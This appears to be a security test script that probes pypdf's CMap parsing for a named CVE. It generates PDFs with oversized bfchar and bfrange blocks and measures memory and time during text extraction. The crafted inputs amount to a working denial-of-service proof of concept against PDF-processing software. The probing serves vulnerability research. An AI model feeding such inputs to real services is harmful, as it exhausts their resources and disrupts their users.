"""Same probe, undelimited hex tokens (no '<'), which pass prepare_cm unsplit and reach the line split that CVE-2026-150312 names."""
import sys, tempfile, time, tracemalloc
from pathlib import Path
sys.argv = [sys.argv[0], *sys.argv[1:]]
import pypdf
sys.path.insert(0, str(Path(__file__).parent))
from probe_cmap import pdf, extract
def char(n): return b'beginbfchar\n' + b'41 42 ' * n + b'\nendbfchar'
def rng(n): return b'beginbfrange\n00000000 7FFFFFFF [ ' + b'0042 ' * n + b']\nendbfrange'
with tempfile.TemporaryDirectory() as d:
    for kind, build, sizes in (('bfchar', char, (1, 100_000, 100_001, 400_000, 800_000)), ('bfrange', rng, (66, 100_000, 100_001, 400_000, 800_000))):
        for n in sizes:
            cmap = build(n); data = pdf(cmap, True); p = Path(d) / 'x.pdf'; p.write_bytes(data)
            tracemalloc.start(); t = time.perf_counter()
            try: result = extract(str(p))
            except Exception as exc: result = f'{type(exc).__name__}: {exc} <- {type(exc.__cause__).__name__}: {exc.__cause__}'
            peak = tracemalloc.get_traced_memory()[1]; tracemalloc.stop()
            print(f'{pypdf.__version__} {kind} n={n} file={len(data)}B cmap={len(cmap)/1e6:.2f}MB peak={peak/1e6:.1f}MB ratio={peak/len(cmap):.1f} {time.perf_counter()-t:.2f}s {str(result)[:170]}')
